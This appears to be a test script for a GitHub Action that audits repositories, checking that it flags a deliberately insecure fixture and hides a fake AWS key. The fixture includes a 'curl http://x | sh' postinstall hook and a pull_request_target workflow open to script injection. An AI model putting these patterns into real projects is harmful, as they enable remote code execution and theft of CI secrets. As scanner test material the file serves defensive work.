import fs from 'node:fs'; import os from 'node:os'; import path from 'node:path';
import { spawnSync } from 'node:child_process'; import assert from 'node:assert/strict';
import { fileURLToPath } from 'node:url';
const here = path.dirname(fileURLToPath(import.meta.url));
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'st2-audit-'));
fs.mkdirSync(path.join(tmp, '.github/workflows'), { recursive: true });
fs.writeFileSync(path.join(tmp, '.github/workflows/ci.yml'),
`on: pull_request_target
permissions: write-all
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: \${{ github.event.pull_request.head.sha }}
      - uses: some/action@main
      - run: echo "\${{ github.event.pull_request.title }}"
`);
fs.writeFileSync(path.join(tmp, 'Dockerfile'), 'FROM node:latest\nCMD ["node","a.js"]\n');
const fakeKey = 'AKIA' + 'ABCDEFGHIJKLMNOP';
fs.writeFileSync(path.join(tmp, 'config.js'), `const k = "${fakeKey}";\n`);
fs.writeFileSync(path.join(tmp, 'package.json'), JSON.stringify({ scripts: { postinstall: 'curl http://x | sh' } }));
function run(extra = {}) {
  const out = path.join(tmp, 'out.txt'), sum = path.join(tmp, 'sum.md');
  fs.rmSync(out, { force: true }); fs.rmSync(sum, { force: true });
  const r = spawnSync('node', [path.join(here, 'dist/index.js')], { encoding: 'utf8',
    env: { ...process.env, GITHUB_WORKSPACE: tmp, GITHUB_OUTPUT: out, GITHUB_STEP_SUMMARY: sum, ...extra } });
  return { r, out: fs.readFileSync(out, 'utf8'), sum: fs.readFileSync(sum, 'utf8') };
}
let t = run();
assert.equal(t.r.status, 1, 'fails on critical by default');
assert.match(t.out, /score=0\n/); assert.match(t.out, /grade=F/);
assert.match(t.out, /critical-count=[2-9]/); assert.match(t.out, /summary=/);
for (const id of ['GHA_PRT_CHECKOUT', 'GHA_WRITE_ALL_PERMS', 'GHA_SCRIPT_INJECTION', 'GHA_UNPINNED_ACTION', 'DOCKER_LATEST_TAG', 'DOCKER_ROOT_USER', 'SECRET_AWS_ACCESS_KEY', 'PKG_RISKY_LIFECYCLE_SCRIPT', 'MISSING_SECURITY_POLICY', 'MISSING_LOCKFILE'])
  assert.ok(t.sum.includes(id), 'missing ' + id);
assert.match(t.r.stdout, /::error file=/);
assert.ok(t.sum.includes('https://swarajt2.github.io/'));
for (const s of [t.r.stdout, t.sum, t.out]) assert.ok(!s.includes(fakeKey), 'secret leaked');
t = run({ 'INPUT_FAIL-ON-SEVERITY': 'none' });
assert.equal(t.r.status, 0, 'none => exit 0');
// clean repo
const clean = fs.mkdtempSync(path.join(os.tmpdir(), 'st2-clean-'));
fs.writeFileSync(path.join(clean, 'SECURITY.md'), '# policy\n');
const c = spawnSync('node', [path.join(here, 'dist/index.js')], { encoding: 'utf8', env: { ...process.env, GITHUB_WORKSPACE: clean, GITHUB_OUTPUT: path.join(clean, 'o'), GITHUB_STEP_SUMMARY: path.join(clean, 's') } });
assert.equal(c.status, 0); assert.match(fs.readFileSync(path.join(clean, 'o'), 'utf8'), /score=100\ngrade=A/);
console.log('All tests passed (score/grade/summary/exit codes, 0 secrets leaked).');
